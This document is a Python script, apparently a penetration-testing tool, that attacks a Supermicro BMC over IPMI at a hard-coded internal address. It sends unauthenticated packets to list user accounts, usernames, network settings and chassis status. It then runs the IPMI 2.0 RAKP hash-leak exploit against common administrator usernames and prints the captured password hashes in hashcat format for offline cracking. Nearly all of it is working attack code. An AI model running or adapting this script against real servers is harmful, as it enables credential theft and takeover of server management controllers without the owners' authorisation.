import socket, binascii, struct, hashlib, hmac, os, time

target = "10.0.0.5"
port = 623

def send_recv(data, timeout=15):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(data, (target, port))
    try:
        r, _ = s.recvfrom(4096)
        return r
    finally:
        s.close()

def ipmi_v15_cmd(net_fn, cmd, cmd_data=b''):
    """Send an IPMI v1.5 command with Auth=None"""
    rs_addr = 0x20
    net_fn_lun = (net_fn << 2) | 0x00
    hdr_chk = (-(rs_addr + net_fn_lun)) & 0xFF
    rq_addr = 0x81
    rq_seq = 0x08
    body = bytes([rq_addr, rq_seq, cmd]) + cmd_data
    body_chk = (-sum(body)) & 0xFF

    ipmi_msg = bytes([rs_addr, net_fn_lun, hdr_chk]) + body + bytes([body_chk])
    rmcp = bytes([0x06, 0x00, 0xff, 0x07, 0x00,
                  0x00, 0x00, 0x00, 0x00,
                  0x00, 0x00, 0x00, 0x00,
                  len(ipmi_msg)]) + ipmi_msg
    return send_recv(rmcp)

print("=" * 65)
print("  IPMI ESCALATION ASSESSMENT")
print("  Target: 10.0.0.5 (Supermicro BMC)")
print("=" * 65)

# === TEST 1: Anonymous session with Get Device ID ===
print("\n[TEST 1] Get Device ID (no auth)")
try:
    resp = ipmi_v15_cmd(0x06, 0x01)  # App, Get Device ID
    if len(resp) > 20:
        cc = resp[20]
        if cc == 0x00:
            dev_id = resp[21]
            dev_rev = resp[22]
            fw_major = resp[23] & 0x7f
            fw_minor = resp[24]
            ipmi_ver = resp[25]
            mfr_id = struct.unpack('<I', resp[28:31] + b'\x00')[0] if len(resp) > 30 else 0
            prod_id = struct.unpack('<H', resp[31:33])[0] if len(resp) > 32 else 0

            print(f"  Device ID:       0x{dev_id:02x}")
            print(f"  Device Revision: 0x{dev_rev:02x}")
            print(f"  Firmware:        {fw_major}.{fw_minor:02d}")
            print(f"  IPMI Version:    {(ipmi_ver >> 4)}.{ipmi_ver & 0x0f}")
            print(f"  Manufacturer ID: {mfr_id} (0x{mfr_id:06x})")
            print(f"  Product ID:      {prod_id} (0x{prod_id:04x})")
            print(f"  [OK] Device info retrieved WITHOUT authentication!")
        else:
            print(f"  Completion code: 0x{cc:02x}")
except Exception as e:
    print(f"  Error: {e}")

time.sleep(1)

# === TEST 2: Get Self Test Results ===
print("\n[TEST 2] Get Self Test Results (no auth)")
try:
    resp = ipmi_v15_cmd(0x06, 0x04)  # App, Get Self Test Results
    if len(resp) > 20:
        cc = resp[20]
        if cc == 0x00:
            test1 = resp[21]
            test2 = resp[22]
            status_map = {
                0x55: "No errors",
                0x56: "Not implemented",
                0x57: "Corrupted/inaccessible",
                0x58: "Fatal hardware error",
            }
            print(f"  Self test result: 0x{test1:02x} = {status_map.get(test1, 'Unknown')}")
            print(f"  Detail: 0x{test2:02x}")
            print(f"  [OK] Self test retrieved WITHOUT authentication!")
        else:
            print(f"  Completion code: 0x{cc:02x}")
except Exception as e:
    print(f"  Error: {e}")

time.sleep(1)

# === TEST 3: Get User Access (check user slots) ===
print("\n[TEST 3] Get User Access - enumerate user slots (no auth)")
try:
    # Get User Access: channel 1, user ID 1
    resp = ipmi_v15_cmd(0x06, 0x44, bytes([0x01, 0x01]))
    if len(resp) > 20:
        cc = resp[20]
        if cc == 0x00:
            max_users = resp[21] & 0x3f
            enabled_users = resp[22] & 0x3f
            fixed_users = resp[23] & 0x3f
            priv = resp[24] & 0x0f
            priv_map = {0: "Reserved", 1: "Callback", 2: "User", 3: "Operator", 4: "Administrator", 5: "OEM"}

            print(f"  Max user IDs:      {max_users}")
            print(f"  Enabled users:     {enabled_users}")
            print(f"  Fixed name users:  {fixed_users}")
            print(f"  User 1 privilege:  {priv_map.get(priv, 'Unknown')} ({priv})")
            print(f"  [CRITICAL] User slot info retrieved WITHOUT authentication!")

            # Enumerate all user slots
            print(f"\n  Enumerating user slots 1-{max_users}...")
            for uid in range(1, min(max_users + 1, 16)):
                time.sleep(0.5)
                try:
                    r2 = ipmi_v15_cmd(0x06, 0x44, bytes([0x01, uid]))
                    if len(r2) > 20 and r2[20] == 0x00:
                        p = r2[24] & 0x0f
                        enabled = (r2[22] >> 4) & 0x03
                        print(f"    User {uid:2d}: privilege={priv_map.get(p, '?')} enabled={enabled}")
                except:
                    pass
        else:
            print(f"  Completion code: 0x{cc:02x} (access denied or not supported)")
except Exception as e:
    print(f"  Error: {e}")

time.sleep(1)

# === TEST 4: Get User Name for each slot ===
print("\n[TEST 4] Get User Name - extract usernames (no auth)")
for uid in range(1, 10):
    try:
        resp = ipmi_v15_cmd(0x06, 0x46, bytes([uid]))  # Get User Name
        if len(resp) > 20:
            cc = resp[20]
            if cc == 0x00:
                username = resp[21:37].split(b'\x00')[0].decode('ascii', errors='replace')
                print(f"  User {uid}: '{username}'")
            elif cc == 0xcc:
                print(f"  User {uid}: (empty/unset)")
            else:
                print(f"  User {uid}: CC=0x{cc:02x}")
    except socket.timeout:
        print(f"  User {uid}: timeout")
    except Exception as e:
        print(f"  User {uid}: {e}")
    time.sleep(0.5)

time.sleep(1)

# === TEST 5: Get LAN Configuration (network info) ===
print("\n[TEST 5] Get LAN Configuration - network details (no auth)")
lan_params = {
    0: "Set In Progress",
    1: "Authentication Type Support",
    2: "Authentication Type Enables",
    3: "IP Address",
    4: "IP Address Source",
    5: "MAC Address",
    6: "Subnet Mask",
    12: "Default Gateway IP",
    13: "Default Gateway MAC",
}

for param, name in lan_params.items():
    try:
        # Get LAN Config: channel 1, param, set selector 0, block selector 0
        resp = ipmi_v15_cmd(0x0c, 0x02, bytes([0x01, param, 0x00, 0x00]))
        if len(resp) > 21:
            cc = resp[20]
            if cc == 0x00:
                data = resp[22:]  # skip revision byte
                if param in [3, 6, 12]:  # IP addresses
                    if len(data) >= 4:
                        ip = f"{data[0]}.{data[1]}.{data[2]}.{data[3]}"
                        print(f"  {name}: {ip}")
                elif param in [5, 13]:  # MAC addresses
                    if len(data) >= 6:
                        mac = ':'.join(f'{b:02x}' for b in data[:6])
                        print(f"  {name}: {mac}")
                elif param == 4:  # IP source
                    sources = {0: "Unspecified", 1: "Static", 2: "DHCP", 3: "BIOS", 4: "Other"}
                    print(f"  {name}: {sources.get(data[0], 'Unknown')}")
                else:
                    print(f"  {name}: {binascii.hexlify(data).decode()}")
            else:
                print(f"  {name}: CC=0x{cc:02x}")
    except socket.timeout:
        print(f"  {name}: timeout")
    except Exception as e:
        print(f"  {name}: {e}")
    time.sleep(0.5)

time.sleep(1)

# === TEST 6: Get Chassis Status ===
print("\n[TEST 6] Get Chassis Status (no auth)")
try:
    resp = ipmi_v15_cmd(0x00, 0x01)  # Chassis, Get Chassis Status
    if len(resp) > 20:
        cc = resp[20]
        if cc == 0x00:
            power_state = resp[21]
            last_event = resp[22]
            misc = resp[23]

            print(f"  Power state: {'ON' if power_state & 0x01 else 'OFF'}")
            print(f"  Power overload: {'YES' if power_state & 0x02 else 'no'}")
            print(f"  Interlock: {'active' if power_state & 0x04 else 'inactive'}")
            print(f"  Power fault: {'YES' if power_state & 0x08 else 'no'}")
            print(f"  Power restore policy: {(power_state >> 5) & 0x03}")
            print(f"  Last power event: 0x{last_event:02x}")
            print(f"  [OK] Chassis status retrieved WITHOUT authentication!")
        else:
            print(f"  Completion code: 0x{cc:02x}")
except Exception as e:
    print(f"  Error: {e}")

# === TEST 7: IPMI 2.0 RAKP Hash Leak (try known usernames) ===
print("\n[TEST 7] IPMI 2.0 RAKP Hash Leak")
print("  (Attempting to extract password hashes without authentication)")
print("  This exploits a design flaw in IPMI 2.0 RAKP protocol")

# We need a proper RMCP+ session for this
# Open Session first
open_sess = bytes([
    0x06, 0x00, 0xff, 0x07,
    0x06, 0x10,
    0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x04,
    0x01, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x08,
    0x01, 0x00, 0x00, 0x00,
    0x01, 0x00, 0x00, 0x08,
    0x01, 0x00, 0x00, 0x00,
    0x02, 0x00, 0x00, 0x08,
    0x01, 0x00, 0x00, 0x00,
])

for username in [b"ADMIN", b"admin", b"root", b"", b"Administrator"]:
    try:
        # Open new session
        r = send_recv(open_sess)
        if len(r) < 16:
            print(f"  Open session failed for user '{username.decode()}'")
            continue

        # Find managed session ID in response
        managed_sid = r[12:16] if len(r) >= 16 else b'\x00\x00\x00\x00'

        console_random = os.urandom(16)

        rakp1 = bytearray([
            0x06, 0x00, 0xff, 0x07,
            0x06, 0x12,
            0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00,
        ])
        rakp1 += managed_sid
        rakp1 += console_random
        rakp1 += bytes([0x04, 0x00, 0x00])
        rakp1 += bytes([len(username)])
        rakp1 += username

        r2 = send_recv(bytes(rakp1))

        if len(r2) > 12 and r2[5] == 0x13:
            status = r2[12]
            uname_display = username.decode() if username else "(empty/anonymous)"

            if status == 0x00 and len(r2) >= 56:
                guid = r2[24:40]
                bmc_random = r2[40:56]
                hmac_hash = r2[56:] if len(r2) > 56 else b''

                print(f"  User '{uname_display}': EXISTS! Hash extracted!")
                print(f"    GUID:      {binascii.hexlify(guid).decode()}")
                print(f"    BMC Rand:  {binascii.hexlify(bmc_random).decode()}")
                if hmac_hash:
                    print(f"    HMAC-SHA1: {binascii.hexlify(hmac_hash).decode()}")
                    # Hashcat format
                    salt = binascii.hexlify(managed_sid + console_random + guid).decode()
                    h = binascii.hexlify(hmac_hash).decode()
                    print(f"    Hashcat -m 7300: {salt}:{h}")
            elif status == 0x0d:
                print(f"  User '{uname_display}': not found")
            elif status == 0x02:
                print(f"  User '{uname_display}': insufficient privilege")
            else:
                print(f"  User '{uname_display}': status 0x{status:02x}")

        time.sleep(1)
    except socket.timeout:
        print(f"  User '{username.decode() if username else '(empty)'}': timeout")
    except Exception as e:
        print(f"  User '{username.decode() if username else '(empty)'}': {e}")

print("\n" + "=" * 65)
print("  ASSESSMENT COMPLETE")
print("=" * 65)
